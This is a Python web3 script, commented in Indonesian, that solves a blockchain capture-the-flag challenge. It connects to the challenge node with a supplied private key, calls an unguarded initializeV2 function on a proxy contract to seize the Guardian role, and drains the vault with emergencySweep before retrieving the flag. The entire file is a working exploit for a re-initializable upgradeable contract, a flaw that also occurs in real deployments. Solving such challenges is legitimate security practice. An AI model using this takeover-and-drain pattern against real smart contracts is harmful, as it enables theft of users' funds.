from web3 import Web3

# 1. Masukkan data kredensial dari tantangan
RPC_URL = "http://209.97.162.104:35/e35ed61b-b62c-490e-b3a1-d9d00fc20dad"
PRIV_KEY = "a300ff0a3b9c050c838bf26418945f6ccac257c9cd1fa7cdd1aee662ef117297"
SETUP_ADDR = "0x9bDB50fc4a995867ebf7B9330C88e68C73D9c8C2"

# Koneksi ke node blockchain CTF
w3 = Web3(Web3.HTTPProvider(RPC_URL))
if not w3.is_connected():
    print("[-] Gagal terhubung ke RPC!")
    exit()

print("[+] Terhubung ke jaringan CTF")

# Setup akun dari Private Key
account = w3.eth.account.from_key(PRIV_KEY)
player_addr = account.address
print(f"[+] Player Address: {player_addr}")

# 2. Siapkan ABI (Application Binary Interface) minimal
# Kita hanya butuh fungsi-fungsi yang akan kita serang
setup_abi = [
    {"inputs": [], "name": "proxy", "outputs": [{"internalType": "contract RamadhanProxy", "name": "", "type": "address"}], "stateMutability": "view", "type": "function"},
    {"inputs": [], "name": "getFlag", "outputs": [{"internalType": "string", "name": "", "type": "string"}], "stateMutability": "view", "type": "function"},
    {"inputs": [], "name": "isSolved", "outputs": [{"internalType": "bool", "name": "", "type": "bool"}], "stateMutability": "view", "type": "function"}
]

# Walaupun ini alamat Proxy, kita berinteraksi menggunakan ABI dari VaultV2
v2_abi = [
    {"inputs": [{"internalType": "address", "name": "_guardian", "type": "address"}], "name": "initializeV2", "outputs": [], "stateMutability": "nonpayable", "type": "function"},
    {"inputs": [{"internalType": "address payable", "name": "to", "type": "address"}], "name": "emergencySweep", "outputs": [], "stateMutability": "nonpayable", "type": "function"}
]

# Instansiasi kontrak Setup
setup_contract = w3.eth.contract(address=w3.to_checksum_address(SETUP_ADDR), abi=setup_abi)

# Dapatkan alamat Proxy dari kontrak Setup
proxy_addr = setup_contract.functions.proxy().call()
print(f"[+] Alamat Proxy ditemukan: {proxy_addr}")

# Instansiasi kontrak Proxy (menggunakan logika V2)
proxy_contract = w3.eth.contract(address=w3.to_checksum_address(proxy_addr), abi=v2_abi)

# Fungsi bantuan untuk mengirim transaksi
def send_tx(contract_function):
    tx = contract_function.build_transaction({
        'from': player_addr,
        'nonce': w3.eth.get_transaction_count(player_addr),
        'gas': 3000000, # Set gas cukup tinggi
        'gasPrice': w3.eth.gas_price
    })
    signed_tx = w3.eth.account.sign_transaction(tx, PRIV_KEY)
    tx_hash = w3.eth.send_raw_transaction(signed_tx.raw_transaction)
    print(f"    [*] Menunggu konfirmasi transaksi: {tx_hash.hex()}...")
    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
    return receipt

# --- MULAI EKSPLOITASI ---

# Langkah 1: Panggil initializeV2 untuk menjadi Guardian
print("\n[!] Mengeksekusi Step 1: Mengambil alih posisi Guardian...")
send_tx(proxy_contract.functions.initializeV2(player_addr))
print("[+] Berhasil menjadi Guardian!")

# Langkah 2: Kuras brankas dengan emergencySweep
print("\n[!] Mengeksekusi Step 2: Menguras Vault...")
send_tx(proxy_contract.functions.emergencySweep(player_addr))
print("[+] Brankas berhasil dikuras!")

# Langkah 3: Verifikasi kemenangan dan ambil Flag
print("\n[!] Mengecek status isSolved()...")
is_solved = setup_contract.functions.isSolved().call()

if is_solved:
    print("[+] Status isSolved: TRUE. Eksploitasi berhasil!")
    flag = setup_contract.functions.getFlag().call({"from": player_addr})
    print(f"\n🎉 FLAG DIDAPATKAN: {flag}")
else:
    print("[-] Eksploitasi gagal, isSolved masih FALSE.")
